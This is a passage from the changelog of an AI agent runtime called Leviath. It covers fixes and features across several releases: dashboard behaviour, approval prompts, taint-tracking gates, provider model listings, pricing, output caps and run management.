  UTF-8 on its own and dropped any that failed, so a CJK character, an emoji
  or a dash cut at a socket boundary took the whole chunk around it with no
  error. The incomplete bytes are now carried into the next chunk, and bytes
  that could never be UTF-8 are marked with U+FFFD rather than dropped.
- The dashboard's help said things its keys no longer do. The bottom bar
  gave an in-place edit "[Enter] confirm" while Enter broke the line, the
  Questions section of `?` offered `Space` to tick a "don't ask again" box
  that #708 removed, and the detail view's help left out `t` (the band's
  two pictures) and `R` (snake the path again). The docs page's Detail view
  table was split in two by a blank line, its main-list table had no row
  for `a`, and the Start button's `Esc` was undocumented.
- A toast for work still in flight ("Starting…", "Logging in…", "Testing…")
  wore the same green check as one for work that had finished, and starting
  a run unattended was a green check while arming the toggle was a warning.
  In-flight toasts now have their own glyph, and an unattended start is the
  warning restated.
- Three dashboard widths were fixed numbers with the frame in hand: a toast
  was always 40 columns (off the right edge under 41), a stage tab's name was
  cut at 10 or 12 columns however wide the strip was, and the kill and delete
  dialogs cut the run id and title at 20 to 24 characters before the widget
  had a chance to wrap them. Each is now sized from the area it draws into.
- `POST /api/models/probe` declared a 10 s timeout on the endpoint it built
  for the form, but the model listing stamped the 30 s side-call default on
  its own request, and a per-request timeout beats the client's, so a
  server that never answered kept the form waiting 30 s. The entry's
  `request_timeout_secs` now bounds the listing too, with the 30 s default
  only for an entry that set none.
- With taint tracking on, `submit_output` was classified with the context
  and todo tools as internal, and was applied before the taint gate ran at
  all, so a Private region could be submitted as the run's answer and read
  off-host through `GET /api/agents/{id}/result` or the dashboard with no
  prompt. It is now an outbound tool with Public clearance, and the gate
  runs before the submission is applied: a tainted answer raises the leak
  prompt (or the policy's verdict) like a `shell` call would, and an
  approved one is applied on the re-run.
- A per-agent MCP server whose idle-disconnect tick fired while one of its
  tools was still mid-call was kept by the executor but forgotten by the pool:
  the pool dropped its lease row and cached tool defs before asking for the
  client, so no later tick ever looked again, the stdio child process never got
  its shutdown, and the tool stayed routable for a run that no longer leased
  it. The client is now taken first, the bookkeeping goes only once it is, and
  a busy server gets another grace window.
- An OpenAI-compatible endpoint entry whose `models`, `serves` or header
  options did not read back out of the provider credentials was quietly
  loosened: an unreadable `models` list became "the config did not say", so
  the endpoint routed any id where the list would have refused the rest, and
  a header with a bad position was dropped. Those options are written by the
  runtime itself, so the failure is a bug; the registry now refuses the
  entry with an error naming it and the option instead of registering a more
  permissive provider.
- The dashboard's run detail strip could show a cache figure over 100%, such
  as `cache 152%`, on a run that was mostly served from the provider's cache.
  The prompt count every provider is normalised to is the fresh input only,
  with cache reads counted separately, and the strip divided the reads by
  that fresh figure. It now shows the share of the whole prompt (fresh plus
  cached) that came from cache, so the figure cannot pass 100%. Stored counts
  and the API are unchanged.
- With taint tracking on, `read_files`, `edit_document`, the `context_*` and
  `todo_*` tools, `submit_output` and `fan_out` were gated as if they sent
  data off the machine, because none had a classification of its own and
  the fallback is the third-party default. Reading two files with anything
  Private in context raised a leak prompt while reading one did not. Each
  now carries its sibling's classification (`read_files` reads like
  `read_file`, `fan_out` spawns like `spawn_agent`, the rest are internal),
  and a test holds every built-in to an arm of its own.
- The dashboard's response box sent on `Enter` while the new-run task box
  broke the line on it, so the same key did opposite things in the two
  long-form boxes on the screen, and a newline in a reply needed `Alt+Enter`.
  `Enter` now inserts a newline in the response box and the in-place
  document editor too, `Ctrl+Enter` sends, and a Send (or Save) button under
  the box, reached with `Tab` or a click, sends on a terminal that cannot
  tell `Ctrl+Enter` from `Enter`. It is the same button the new-run screen
  starts a run with. Single-line boxes keep `Enter` as submit.
- The unattended warning on the dashboard's new-run screen offered a "don't
  ask again" box, so after ticking it a second `Ctrl-Y` on, off, and on
  again armed the setting with no dialog, which read as the toggle
  misbehaving rather than remembering. Every switch to on now shows the
  warning; the box is gone. Nothing about it was ever written to disk, so
  there is no saved value to drop.
- The dashboard cut text to fixed character counts whatever the terminal
  width: the detail view's model name stopped at 24 characters and its
  working directory at 42 with most of a 200-column row empty, the header
  title and the review prompt were capped the same way, and a run table cell
  longer than its column was clipped at the edge with no sign anything was
  missing. Those lines now shrink only where they do not fit, least important
  part first (the model before the directory, the title before the status),
  and cells are cut to their column with an ellipsis. The cut is measured in
  terminal columns rather than bytes, so a title with em dashes or emoji is
  no longer shortened to a third of its room.
- The toast for turning unattended on carried the warning icon, which was a
  pause glyph, and the one for turning it off carried the green check, so on
  read as held back and off as armed. The warning icon is now `!`, and the
  three unattended toasts say ON or OFF in so many words.
- An approval prompt nobody answered before `[limits] interaction_timeout_secs`
  was reported to the model as `User declined tool call`, as if a person had
  refused it. A six-hour deep-researcher run lost all three of its report
  writes that way with nobody at the dashboard. The result now says that no
  one answered the prompt within the timeout, names the timeout, and says
  how to change it; `lev timeline` labels that parked time as waiting on
  children or prompts rather than children alone.
- In the new-run screen, turning unattended back on re-asks the warning, and
  its focus starts on "Keep asking me", so an Enter meant as "yes" declined
  it with nothing but a log line to say so. The decline is now a toast, and
  the help bar shows `unattended: on` or `off` rather than only the key.
- Sums that a hostile number could overflow (pricing, stream byte counts, the
  rate limiter's window, region and layout sizes) saturate instead of aborting
  the daemon (#649).
- `Debug` output never prints a secret: `SpawnArgs` redacts its callback
  secret and the Rhai host's request redacts header values (#650).
- Residual panics on malformed input in restore, spawn, the installer and the
  providers are errors; the dump directory is created private; the control
  client caps a reply line; an MCP notification has a deadline; the OAuth
  client is reused (#651, #652).
- The parked log buffer taken over by the TUI is bounded and reports how many
  lines it dropped (#652).
- A dependency bump to rhai 1.26 broke streaming Rhai providers, because
  `FnPtr::new` no longer accepts a name starting with an underscore. The chunk
  sink is `leviath_emit_chunk`; scripts are unaffected, they call
  `on_chunk.call(...)` (#677).
- The docs no longer tell you to restart the daemon for things that now reload.
  The config schema's `[limits]` description, the `mcp_idle_disconnect_secs`
  field doc, the tool-lane advice in troubleshooting, and the interaction
  deadline all said the daemon reads them once at start-up. `tools.md` said a
  parked agent holds a lane slot until a restart, when it hands the slot back
  and comes back parked. The pages that never mentioned what changed now do:
  provider keys, `rules/*.rhai`, pool and lane resizing, the taint gate on
  `submit_output`, and a run that waits for a person with no timer. The
  glossary gained gateways and deny-with-feedback, and the API reference says
  that every route can answer 401 and lists the two MCP write routes.

### Changed

- Runs now wait for you. A prompt that needs a person (a tool approval, an
  `ask_user_*` question, a taint gate, an interaction point) waits until it is
  answered, however long that takes; it used to be denied after an hour by
  default, which failed the run the moment you were away for longer than
  that. `[limits] interaction_timeout_secs` is now unset by default and is the
  opt-in: set it to bound the wait for a run nobody will be watching. The
  wait is not counted against a `stuck_after_minutes` edge, a run parked on a
  prompt is still parked after a daemon restart, and `lev setup` no longer
  writes a timeout into a fresh config. A config with `interaction_timeout_secs
  = 0` keeps working (it means unset). The tool result for a prompt that closed
  without an answer only mentions a timeout when one is configured.
- A `[model_providers.<name>]` entry with `kind = "openai-compatible"` no
  longer loads with a key the endpoint does not read; the error names the
  entry, the keys, and the ones it does read. Unrecognised keys on a script
  entry are forwarded to the script's `initialize`, and the same field
  carried them for an endpoint, where nothing read them: a misspelled
  `models` left the endpoint with no catalogue and a misspelled `headers`
  sent none, and the unknown-key warning could not see either.
- `lev models list` and `lev models show` ask the configured providers what
  they serve, by default. Each provider is asked side by side, within five
  seconds; what it says replaces the compiled-in rows for it, and one that
  could not be asked keeps them with a warning naming it. The table gains
  RELEASED and per-million price columns, sorts newest first within a
  provider, and ends with a line saying how many rows came from a listing and
  how many from this build. `show` no longer needs `--provider`: every
  provider is asked and the first to carry the id answers, saying whether its
  numbers came from the listing or the table. The way back is `--offline`,
  which prints this build's table alone and touches no network; `-r/--remote`
  is still accepted and does nothing, for scripts written when the listing
  was opt-in. `GET /api/models` carries `supports_temperature`, `learned`,
  `released`, `retires` and `pricing` beside what it had (#568).
- What a provider's models can do is learned from that provider's own
  listing, one shape for all of them, and merged under the operator's
  overrides. A compiled table said `gpt-5.5` took a temperature after the
  model had started refusing one, and had no `claude-*-5` on OpenRouter while
  the gateway served them. Measured per provider rather than assumed:
  OpenRouter fills both limits, the supported parameters and the prices;
  Anthropic's listing is read past its first page of twenty and fills the
  limits and release dates; OpenAI fills ids and dates only; Google fills the
  limits and whether sampling is allowed; Ollama fills the window and whether
  the model calls tools. A model that refuses a temperature is not sent one
  again, whatever the table or an override says.
- The published list prices for OpenAI, Anthropic and Google live in
  `crates/leviath-providers/pricing/rates.toml` rather than in Rust, and each
  row names where it came from. `lev models list` prints `n/a` where nothing
  prices a model instead of a blank, and `lev models show` names a table
  row's source and the day the table was read. A model that gains a row goes
  from unpriced to a computed (still not exact) cost.
- MCP tool calls in one batch no longer wait on each other across servers.
  The executor held one lock around every call, so a batch naming a slow
  server and a fast one ran the fast one after the slow one finished. Each
  server now has its own lock: calls to different servers overlap, calls to
  the same server still run one at a time in order, and the agent still
  receives the whole batch at once before its next turn.
- `lev dash` stats only what can change on each poll tick and keeps parsed run
  records instead of re-reading them: 34% less CPU with 750 runs, 42% while
  scrolling (#673).
- The release binary is 1.7 MB smaller: the tiktoken vocabularies no
  supported model uses are no longer linked (#672).
- `[rate_limits.<provider>] tokens_per_minute` is enforced. It was parsed and
  recorded but nothing waited on it (#651 documented that); now a call waits
  when the tokens reported back over the last minute have reached the cap,
  the same way it already waited on `requests_per_minute`. `0` means no token
  limit.
- Every CodeQL finding is resolved in code (17 alerts, none dismissed) and the
  scan is a required check. `CONTRIBUTING.md` has the recipe for running the
  same queries locally (#679).
- Internal: one path-confinement function, one streaming parser behind the
  three providers, table-driven model capabilities, typed manifest readers,
  named run-directory files, and the largest runtime files split. No behaviour
  change; the refactors carry 100% coverage on Linux, macOS and Windows
  (#653-#663, #674).

### Added

- `GET /api/scripts?agent=<name>&include=candidates` also lists the `.rhai`
  files under that agent's directory that nothing declares, as
  `kind: "unknown"` with `declared: false`, so an editor can offer a picker for
  `[stages.*.output].validator` and the hooks. Without the parameter the
  listing holds exactly what it held before: a file appears once something
  names it, which is circular for a picker but right for "what will load".
  Every entry now carries `declared`, and an agent-scoped one carries
  `relative_path`, the spelling that goes into a manifest. The scan is bounded
  (four levels, 128 directories, 256 files), reports `.rhai` files only, and
  follows no symlink out of the agent's own directory. A hook or validator
  declared in a subdirectory is listed rather than dropped, and
  `GET/PUT/DELETE /api/scripts/{kind}/{name}` opens it under the relative name
  the listing reports, with the separator percent-encoded
  (`output_validator/validators%2Fa2ui`); every part of the name is still a
  safe path component and the result still has to resolve inside the agent's
  directory. Announced as `scripts.candidates` (#738).
- `POST /api/update` carries out the update `GET /api/update` describes,
  behind `--allow-admin`: the same plan, run in the background. It answers
  202 with a job id, sends every step as `update_progress` on `/ws` with
  `update_finished` last, and `GET /api/update/jobs/{id}` answers the same
  record for a client that polls; the last eight jobs are kept, and a second
  POST while one runs is a 409 naming it. The body chooses `binary`, `agents`
  and `migrations`, each on unless set false. A `cargo install` copy is
  advised rather than rebuilt, a blueprint you edited locally is left alone
  and counted, and the restart is reported (`restart_required`,
  `restart_hint`) rather than performed, since the running server and daemon
  keep the old binary until they restart (#638).
- `lev.exe` carries a version resource (product, version, publisher,
  description) and, on the alpha build where the signing account's secrets
  are set, an Authenticode signature through Azure Artifact Signing; beta and
  stable promote the alpha artifacts, so the signature travels with them. A
  fork or a PR build still produces an unsigned binary and says so. An
  unsigned console exe with no version block that talks to the network and
  spawns processes is the shape antivirus heuristics score worst, and an
  install Defender quarantines is not an install.
- A `config.toml` that will not load is now something Leviath reports rather
  than a fact it keeps to itself. The daemon has always kept serving the last
  config that loaded when a save did not parse, which is right, but the only
  sign of it was one line in `daemon.log` - so a typo made every later edit do
  nothing, silently, and the file looked applied. It is now a state with a shape
  and five places that show it: `lev run` prints one line before the run starts,
  `lev ps` puts it under the run table, `lev doctor` fails its `config` check
  with the position or the key, `lev dash` holds a warning across the top row
  for as long as the file is broken, and `lev validate` says which of its checks
  it had to skip. A syntax error carries a line and a column; a value that
  parsed and was then refused carries the dotted key it belongs to. Everything
  clears itself when the file parses again, with nothing restarted.
- `GET /api/config` carries a `config_error` object with the kind, path,
  one-line message, line and column or key, when it was first seen, and a note
  saying the running config is the last one that loaded, plus `config_mtime` for
  the config actually in force, so a client that just wrote the file can tell
  whether the write was picked up. `/ws` sends a `config_health` frame on each
  edge - broken, and loading again. Announced as the `config.health` capability.
- `lev serve` holds at most 64 requests in flight and gives each 30 seconds; the
  65th is answered 503 at once and a request past its deadline 408, both in the
  usual `{"error": ...}` shape. `--max-concurrent-requests` and
  `--request-timeout-secs` set them for one server, `[serve]
  max_concurrent_requests` and `request_timeout_secs` for every one, a flag wins
  over the config file, and `0` switches a limit off. The websocket routes are
  outside both, and `GET /api/config` reports the values in force under
  `limits`. Before this the router had an auth layer, an optional CORS layer
  and axum's 2 MiB body limit, and nothing bounded how many handlers a client
  could hold open or for how long.
- `lev serve --no-remote-seed-commands` treats every spawn as if it carried
  `"no_seed_commands": true`, so a blueprint's `seed = { command = ... }`
  regions never run for a run started over the API. `lev run` on the host is
  as it was; `[security] allow_seed_commands = false` remains the
  machine-wide switch.
- A tool approval can be denied with feedback. The prompt's fifth option, "Deny with feedback",
  opens the dashboard's response box; `lev respond <id> --deny --feedback "..."` and `feedback`
  beside `approved: false` on `POST /api/agents/{id}/interaction` send the same thing. The text
  reaches the model inside the refused call's tool result, as
  `[denied] User declined tool call 'bash'. Feedback: <text>`, so its next turn is a redirect
  rather than a guess; it is in the run's journal and on the `tool_call_finished` event with the
  rest of the result. A deny without feedback is unchanged. Announced as `interaction.feedback`.
- `[model_providers.<name>] kind = "openai-compatible"` reaches any server that speaks
  OpenAI's chat API (llama.cpp, LM Studio, vLLM, BionicGPT, a gateway) natively, with no
  Rhai script: `base_url`, an optional `api_key`, `headers` and a `models` fallback for a
  server that does not list its own. Models are detected from `GET /models`. `lev setup`
  offers llama.cpp and LM Studio as presets and a custom entry, each repeatable, with the
  detected models offered as the default. `GET /api/config` reports each gateway's `kind`,
  `header_names` and `models`, `PUT /api/config` accepts `kind`, `headers` and `models`,
  and `POST /api/models/probe` (admin) asks a server what it serves before the write.
- `cargo xtask prices` refreshes the vendor price table from OpenRouter's
  public catalogue cross-checked against LiteLLM, writing a row only where
  the two agree within 5% and refusing a move it does not believe. A weekly
  workflow runs it and opens an auto-merging PR when the table changed, so
  the prices stay current without a person transcribing them.
- In `lev dash`'s new-run screen, Enter now breaks the line in the task box
  and Ctrl+Enter starts the run. A Start button sits under the editor (Tab
  reaches it, Enter or Space or a click presses it) for terminals without the
  kitty keyboard protocol, where Ctrl+Enter arrives as a plain Enter. The
  dashboard asks the terminal for that protocol when it offers it.
- `lev dash`'s detail view has a Final pane (`f`, or the `[f] final` chip),
  shown once the run has submitted an answer. It reads the answer through the
  same function `GET /api/agents/{id}/result` serves it from, so the two
  cannot differ; the Output pane keeps showing what the stage wrote along the
  way, which for a model that chatted one answer and submitted another is
  different text.

## 0.5.5 - 2026-08-27


- Fixed: a stage whose model can answer at nearly the width of its own context
  window could be rejected outright for asking. The reply budget was everything
  the window had left after the prompt, and "what the prompt costs" there is
  `estimate_tokens`, bytes over four, while the provider counts with its own
  tokenizer and counts the tool schemas besides. Measured on a wide-researcher
  run against grok-4.6 (500k window, 450k output cap): the window put the prompt
  at 106,172 tokens and asked for the other 393,828 back, the provider counted
  the same prompt at 108,277, and the call died on `maximum context length is
  500000 tokens. However, you requested about 502105 tokens`. The budget now
  keeps a sixteenth of the prompt back as headroom, which costs nothing anywhere
  the model's own cap is the smaller number and is the difference between a
  shorter answer and a dead stage where it is not.

## 0.5.4 - 2026-08-27

- Fixed: a tool call streamed from the native Anthropic provider arrived as two
  calls, and the second one had no id, so the turn after it was rejected before
  the model saw it: `messages.N.content.M.tool_use.id: String should match
  pattern '^[a-zA-Z0-9_-]+$'`. `content_block_start` numbered the call and then
  advanced the counter, so every `input_json_delta` after it - that call's own
  arguments - was filed one index further on, and the collector, which keys by
  index, built one call carrying an id and no arguments and a second carrying
  arguments and an empty id. Any streamed run that called a tool on that
  provider died on its next turn, which is every run of a bundled agent whose
  stage names a Claude model on a machine holding an Anthropic key. The same
  models served through OpenRouter were never affected: that is an
  OpenAI-shaped stream and a different parser, which is why this reached a
  release.

## 0.5.3 - 2026-08-27

- Fixed: `lev dash` no longer reads every run's context window on every tick.
  The context is the largest file in a run directory, and the only thing that
  draws it is the detail view's context card - which shows one run. Reading all
  of them made opening the dashboard cost the whole history: measured on 750
  runs holding 194 MB of `context.json` between them, the run list took 1.4s to
  appear (3.9s from a cold page cache) and the process sat at 267 MB resident.
  It now reads the window for the run the cursor is on: 0.10s to the list, and
  32 MB.

- Added: the per-stage ledger carries a price. `cost_usd`, `unpriced_calls` and
  `cost_is_exact` now sit on every stage record, meaning exactly what they mean
  on a run: `null` is unknown rather than free, and `cost_is_exact` says whether
  the figure is the provider's own or a reconstruction from published rates. The
  tokens were always there and the conversion was not, so a console drawing a
  run's graph could annotate a node with how long it took and not with what it
  cost - and the obvious workaround, multiplying tokens by a rate card of its
  own, produces a fourth answer that disagrees with the run's, the stage's and
  the invoice. Served by `GET /api/agents/{id}/stages` behind the new
  `runs.stages.cost` capability, and shown by `lev stages` in a `COST` column.
- Added: each stage record splits itself by visit. `visits` carries one entry
  per entry into the stage, with its own `entered_at`/`left_at`, token counts,
  cost, and working clock. A stage record accumulates across revisits, which is
  the right total for the stage and the wrong shape for a graph of the path a
  run took, where a stage entered twice is two nodes; attributing the sum to
  the first node overstates it and splitting it evenly invents a division, and
  a reader can see neither mistake. The boundaries are cut where the run
  actually enters and leaves a stage, so no call lands in the wrong stay.
  `visit_count` counts every entry and the list stops at 128, so a
  `visit_count` above `visits.length` says the split is partial and the stage's
  own figures are the complete ones. `lev stages --visits` prints it.
- Changed: a stage's token counts now include the compaction and routing calls
  made while the run was in it. They were counted against the run and against
  no stage, so a stage that compacted its window - which can be the most
  expensive request the run makes - reported only the cheap half of its bill,
  and the per-stage ledger answered "which stage cost me that" incorrectly for
  exactly the runs where the question is worth asking. The run's title call is
  still excluded: it happens once at spawn beside the run and belongs to no
  stage of it, so the stages can sum to slightly less than the run's own total.

- Changed: `lev dash` asks the daemon for its open interactions and the runs
  it holds from a background task rather than inline in the draw loop. The
  socket can no longer stall a frame whatever the daemon is doing, and the
  asking drops from twice per 100ms frame to once per 300ms, which is nearer
  the rate a run's status actually changes at. A round is published whether
  or not the daemon answered, so a silent daemon leaves the disk view at face
  value instead of condemning every run as stale. This is not a fix for the
  reported dashboard freeze: measured against a real daemon held with
  SIGSTOP, a control request returns in 0.04s rather than parking for its
  30s deadline, and both builds kept drawing and taking keys throughout.

- Fixed: a deleted run no longer comes back. The persistence lane ran
  `create_dir_all` before every write, so the next message for a run - a
  heartbeat snapshot, a journal append, or just the closing write of a run
  being cancelled - rebuilt the whole directory: `meta.json`, `context.json`,
  the stage logs and the transcript, seconds after the console said it was
  gone. Deleting a run the daemon was still holding therefore looked like it
  did nothing at all, and deleting it again did nothing again, until the daemon
  happened to be finished with it. A run directory is created once, by whoever
  starts the run; after that its existence belongs to whoever is looking after
  the machine, and the lane now drops writes for a run whose directory has been
  removed instead of putting it back.

- Changed: a fan-out pass starts at most four workers before handing the tick
  back. Starting a worker reads and checks its blueprint, compiles its script
  tools and builds its sandbox on the driver thread with every other run
  frozen, and `fan_out_collect` used to start the whole queue in one pass:
  measured with a thirty-worker probe, 4 to 5 ms each and 140 ms for all
  thirty. The rest of the queue now drains over the following passes of the
  same wake, after the other systems have had their turn. Each start is
  logged with its cost, so a blueprint whose workers are expensive to start
  says so in the daemon log rather than in a frozen tick.

- Fixed: a raised output cap survives a daemon restart. The per-stage runtime
  counters are rebuilt from zero on restore and the raised-cap flag lived
  only there, so a run resumed after a restart retried at the cap that had
  already cut its reply off, and paid for that reply a second time before
  raising. The cut-off is now written to the stage ledger as
  `output_cap_raised`, which does survive, and read back into the current
  stage on restore.

- Fixed: two cache markers landed where nothing could read them back. The
  batch-tool and shell hint blocks are the first bytes of every stage request
  and the same bytes every time, but they carried the default `rewritten`
  volatility, which the Anthropic breakpoint chooser reads as "the prefix
  moves from block zero", so no request ever got its stable-prefix marker.
  They are stable now.
- Fixed: through OpenRouter, `cache_control` was sent only for models whose
  name contains "claude". Gemini reads the same markers there and has the
  same four-marker limit; measured on a research run it reported zero cached
  tokens on 200,000-token prompts. It gets them now. Upstreams that cache by
  prefix on their own, or not at all, are still sent plain text, so an
  unknown field cannot be refused.

- Changed: the routing call shares the stage call's cached prefix. The "which
  stage next?" call re-sent the whole context to get one word back and could
  not be served from the provider's cache: it was assembled separately from
  the stage call, with no hint blocks, no stage metadata and no tools, so its
  prompt differed from the first byte. On a 170,000-token window that was
  three cold full re-sends per run in the root alone, and two in every
  worker. It is now the stage's own request with three fields changed: a
  256-token answer budget, a fixed temperature, and `tool_choice: none` in
  the provider's own wire shape, so the tool list can stay in the prefix
  without the model being able to answer with a tool call. A provider whose
  wire shape is not known here keeps the old tool-less request, which is a
  cold prefix but a safe one.

- Changed: `deep-researcher` and `researcher` stop carrying raw sources into
  the stages that never read them. Measured on a 77-minute run: `sources`,
  125,000 tokens of fetched pages, rode in every call of challenge,
  synthesize, polish and summary; polish's fixed 24,000-token cap was smaller
  than the report it was rewriting, and the stage lost twenty minutes
  re-sending replies the cap cut off; and the six workers each wrote a 20,000
  to 30,000 token report the root never opened, because analyze was told the
  findings "are not files". Polish's cap is now `"100%"`, whatever the model
  in front of it can give; those four stages hide `sources`, and the worker's
  summarize and summary hide `raw_findings`; summary is told its only tool is
  `submit_output`; and analyze reads every worker report named in
  `sub_findings`, which the worker's summary now names by its exact path.
  Everything else is carried exactly as before. Both versions are bumped, so
  `lev setup` reinstalls them.

- Added: `[stages.<name>.context] hide`, the regions a stage leaves out of
  its prompt. A stage could narrow its window only by re-declaring the whole
  layout under `[stages.<name>.context.regions]`, which re-resolves every
  budget against that stage's model and drops entries that no longer fit;
  nobody used it, and the bundled deep-researcher carried 125,000 tokens of
  raw sources into every call of five stages whose instructions never read
  them. `hide = ["sources"]` changes nothing else: the content stays, every
  other stage sees it, and the global budgets stand. A name no layout
  declares fails the load, the always-visible regions cannot be hidden, and a
  tool result routed to a hidden region is refused the way routing to an
  undeclared one is.
- Fixed: the hidden set describes only the stage being entered. A stage with
  neither `regions` nor `hide` carries everything; it used to inherit the
  previous stage's hidden set, so a stage after a narrowed one lost regions
  it never asked to lose, which is what the docs already said did not happen.

- Added: `max_output_tokens` takes a share of the model's window or of a
  region. A bare number is the wrong shape for a stage whose reply is "the
  whole report, rewritten": the bundled deep-researcher set 24000 on that
  stage, the report was larger, and every reply was cut off, when what the
  author meant was "as much as this model can give", which depends on the
  model the stage lands on. The parameter now also takes `"40%"` of the
  model's context window, and `"100% of claims"` (or the table
  `{ percent = 100, of = "claims" }`), that share of a named region's budget,
  so a stage that fills a region may fill all of it. Relative caps are
  resolved when each request is built, against the model actually in use, and
  never exceed that model's own maximum. A cap the loader cannot read fails
  the load with the stage named, rather than reaching the provider as a
  nonsense parameter or as no cap at all.

- Fixed: a text-only reply the stage accepts is kept. `handle_empty_response`
  took it as the stage's last word and then dropped it: nothing put it in the
  conversation. A transition gate that bounced the stage back was therefore
  talking to a model with no memory of what it had just said, and a stage
  told "you have not written the file yet" with no draft in front of it
  drafts the whole thing again rather than splitting the one it had. The
  reply now goes into the conversation like every other turn; an empty reply
  still leaves no empty turn behind.

- Fixed: a reply cut off at the output cap is sent back, not repeated. A
  deep-researcher run lost twenty minutes to five identical 23,000-token
  replies: the stage's `max_output_tokens` was smaller than the report it was
  asked to rewrite, the provider said so with `finish_reason = length`, and
  nothing downstream listened. The finish reason was dropped on the way in, a
  tool call with half-written arguments was run with `{}`, and a cut-off text
  reply was accepted as the stage's answer and then discarded without a word,
  so the exit gate's "you have not written the report yet" was all the model
  ever heard, and it sent the same reply again. The verdict now travels:
  what arrived is kept, the cause is explained, the work is asked for in
  pieces, and the retry goes out with the cap raised to the model's own
  maximum, which is the room the reply did not have. Unparseable argument
  text is kept as text and refused with the same explanation instead of being
  run as an empty object, and a finish reason this build does not recognise
  no longer passes as complete.

- Added: `lev timeline`, where a run's wall-clock time went. `lev stages`
  says what each stage cost; nothing said what a run was doing for an hour.
  The journal already timestamps every model call, tool batch, tool result
  and status change, so the split between model time, tool time and time
  parked on children is exact. The one heuristic is a warning for
  back-to-back same-stage replies of the same large size, which is what a
  reply cut off by the stage's output cap and retried looks like. `--tree`
  walks the children and reports the peak number of calls per model in flight
  at once, which is how an oversubscribed per-model slot cap shows up.

- Added: a stage's model chain can be reordered with the mouse in the agent
  editor. Each model row carries a `⠿` grip; press it, drag up or down the
  chain, and let go. The rows reorder as you drag, so the drop is what you
  saw, and the document is only written on release - one undo entry for the
  whole move, and none at all for a drop back where it started. The grip is a
  small target on purpose: dragging anywhere else on the row still selects
  text, so a model id stays something you can highlight and copy. `←` `→` on a
  model row still move it a place at a time.
- Changed: moving a model in the chain lifts and inserts rather than swapping
  with its neighbour. The two agree for the single step the arrow keys make,
  but a drag crosses several rows at once, and swapping the ends of such a
  move would fling the entry the pointer had just passed back to where the
  dragged one started.
- Fixed: deleting a run now deletes the sub-agent runs beneath it. A fan-out
  worker or a `sub_agent` spawn is a run of its own, but it exists because
  something started it and it is drawn nested under that run, so deleting the
  parent alone left the children on disk with nothing above them. That was not
  a handful of stale rows: the dashboard treats a run whose parent is absent as
  a root, so deleting a research run with nine workers under it emptied one row
  and promoted nine. `DELETE /api/runs/{id}`, the bulk `DELETE /api/runs`, and
  `d` in the dashboard all take the whole tree now, deepest first. The walk
  only goes downwards - deleting one worker leaves the run that started it and
  the workers beside it exactly where they were.
- Changed: a live sub-agent run refuses its parent's delete with a **409**
  naming the run to cancel, the same way the route already refused to delete a
  run it could see was live. Half a tree is not a state anything downstream
  knows how to read. The dashboard's delete confirmation now says how many
  sub-agent runs go with the selection before you answer.

## 0.5.2 - 2026-08-27

- Fixed: a stage naming a model its provider does not carry is now a validation
  error and a refused spawn, instead of a run on some other model. Nothing had
  ever checked a model id against the provider that would serve it: pinned
  `provider/model` pairs were taken on trust at resolution, and `lev validate`
  only compared them to a table compiled into the build covering Anthropic,
  OpenAI and Google. A custom Rhai provider was therefore never checked at all,
  so a stage pinned to `groq/llama-3.1-70b` on a `groq.rhai` that serves nothing
  of that name validated clean, spawned clean, and quietly ran on whatever the
  fallback chain reached. `lev validate` now asks each provider the blueprint
  pins what it serves, using the same primed registry the runtime resolves
  against, and reports `unserved-model` as an error - which `--json` carries and
  the exit code reflects. The daemon refuses such a spawn with the provider and
  model named.
- Added: `catalog-unchecked`, a warning naming a script provider that loaded but
  has neither a `list_models(state)` function nor a `[model_providers.<name>]
  serves` list, so it has never said what it takes and its model ids went
  unchecked. `serves` is read from `config.toml` with no network and no key,
  which makes it the way to get a script provider checked in CI.
- Changed: `no-reachable-provider` now judges an entry that names a model and no
  provider, which is the form every bundled blueprint is written in. It used to
  skip any stage holding one, because it had no registry to ask which providers
  serve a bare name; it now has the resolver's own answer. A stage naming a
  single misspelled model produced no finding at all before this and now says so.
  Its message lists entries the way the blueprint writes them, bare or
  `provider/model`, rather than provider names alone.
- Changed: a fallback whose provider says it does not carry that model is
  dropped from a stage's failover chain rather than left in it, so a failover
  cannot spend a step dispatching to a pair the API will reject.
- Changed: the dashboard's detail view draws the run's path instead of its
  blueprint. One box per stage visit, in the order the run walked them, snaking
  across rows so it stays compact and grows a row at a time while you watch:
  three passes through `implement` are three boxes, `implement`,
  `implement (2)` and `implement (3)`, each with the time it was entered and
  the iterations it took. Before this the band painted the run onto the whole
  blueprint, which answers a different question - the visited stages kept their
  blueprint layer and slot, so a path read as a sparse slice of a big picture
  with the revisits collapsed into a `×3` badge, and the band usually had to pan
  to show any of it. The rows alternate direction so the last box of a row sits
  directly above the first box of the next, which turns the hand-off between
  them into a short vertical hop; the band grows a row taller when the path
  wraps and pans past that, keeping the current stage on screen. `t` swaps the
  band to the whole blueprint and back, boxes drag and the canvas pans, and `R`
  re-snakes a path you have rearranged. The stage explorer on `g` now opens on
  the whole blueprint rather than the path, since the band beside it is already
  the path; `t` there still narrows it to the path and the options. This is the
  same pair of pictures The Lair shows on the web.

- Changed: a provider that answered and then went quiet is waited out longer
  than one that was never there. Four attempts at 1s, 2s and 4s is seven seconds
  of tolerance, after which the run parks and waits for somebody to type
  `lev resume` - and almost nothing that interrupts a network is over in seven
  seconds. A wifi handover, a VPN reconnecting, a laptop waking all outlast it,
  so runs were reliably parked for conditions that would have cleared on their
  own. A timeout or a connection that died part-way now starts at five seconds
  and doubles, covering about thirty-five. A name that does not resolve or a
  port that refuses keeps the fast schedule, because that answer is instant and
  identical however long you wait. `inference_retry_attempts` still sets how
  many tries there are, and the five-minute ceiling on one call's waiting is
  unchanged.

- Fixed: a script tool's `web_fetch` no longer reuses a connection the far end
  has already closed. That client pools deliberately, and reqwest holds an idle
  connection for ninety seconds while plenty of servers drop theirs sooner, so a
  fetch could fail on a socket that was dead before it was picked up. It now
  keeps one for thirty seconds, and bounds the handshake separately so a host
  that accepts a connection and then does nothing cannot hold the agent's other
  fetches behind it.

- Changed: a model that can stream is now asked to. It makes no difference to
  what an agent sees - the chunks are folded back into one finished turn before
  anything reads it, because half a sentence is not something a run can act on -
  and every difference to the connection. A buffered call sends nothing back
  until the model has finished thinking, so a long turn was a socket that had
  been silent for minutes, and a NAT, a VPN or a corporate proxy takes a silent
  socket for a dead one and closes it, failing a request that was going
  perfectly well. Every provider had implemented streaming and nothing in the
  daemon had ever called it. `[limits] stream_inference = false` returns to
  buffering, and a provider that does not offer streaming for the model in hand
  is called the old way regardless.

- Fixed: a streamed call reports its tokens, its cost and its tool calls the way
  a buffered one does. Three things had to be true before streaming could be
